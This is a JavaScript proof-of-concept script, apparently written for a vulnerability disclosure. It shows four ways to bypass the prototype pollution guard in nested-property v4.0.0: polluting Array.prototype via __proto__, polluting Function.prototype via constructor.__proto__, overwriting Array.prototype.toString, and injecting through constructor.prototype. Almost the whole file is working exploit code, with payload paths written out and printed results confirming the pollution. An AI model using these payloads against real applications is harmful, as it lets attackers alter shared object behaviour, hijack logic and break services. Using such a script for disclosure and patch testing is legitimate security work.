/**
 * Proof of concept for the incomplete prototype pollution guard in nested-property v4.0.0.
 *
 * Run:
 *   npm install
 *   node pocs/prototype-pollution-poc.js
 */

"use strict";

const np = require("nested-property");

console.log("=== nested-property v4.0.0: Prototype Pollution Bypass PoC ===\n");

// Baseline: direct writes to Object.prototype trigger the v4.0.0 guard.
console.log("--- Baseline: Object.prototype via __proto__ ---");
try {
  np.set({}, "__proto__.polluted", true);
  console.log("[baseline] Object.prototype write succeeded (unexpected)");
} catch (err) {
  console.log(`[baseline] Blocked with ${err.name}: ${err.message}`);
}

// Vector 1: Array.prototype pollution via __proto__
console.log("\n--- Vector 1: Array.prototype via __proto__ ---");
try {
  np.set({ data: [] }, "data.__proto__.polluted", true);
  console.log("[1] Array.prototype.polluted:", Array.prototype.polluted);
  console.log("[1] Object.prototype.polluted:", Object.prototype.polluted);
  console.log("[1] [].polluted:", [].polluted);
} finally {
  delete Array.prototype.polluted;
}

// Vector 2: Function.prototype pollution via constructor.__proto__
console.log("\n--- Vector 2: Function.prototype via constructor.__proto__ ---");
try {
  np.set({}, "constructor.__proto__.polluted", true);
  console.log("[2] Function.prototype.polluted:", Function.prototype.polluted);
  console.log("[2] (function(){}).polluted:", (function () {}).polluted);
} finally {
  delete Function.prototype.polluted;
}

// Vector 3: Overwriting a built-in method on Array.prototype
console.log("\n--- Vector 3: Array.prototype method hijacking ---");
const originalArrayToString = Array.prototype.toString;
try {
  np.set({ data: [] }, "data.__proto__.toString", () => "HIJACKED");
  console.log("[3] [1,2,3].toString():", [1, 2, 3].toString());
  console.log("[3] ({}).toString():", ({}).toString());
} finally {
  Array.prototype.toString = originalArrayToString;
}

// Vector 4: Array root with constructor.prototype
console.log("\n--- Vector 4: Array root + constructor.prototype ---");
try {
  np.set([], "constructor.prototype.injected", "owned");
  console.log("[4] [].injected:", [].injected);
  console.log("[4] ({}).injected:", ({}).injected);
} finally {
  delete Array.prototype.injected;
}

console.log("\nAll 4 bypass vectors succeeded without throwing ObjectPrototypeMutationError.");
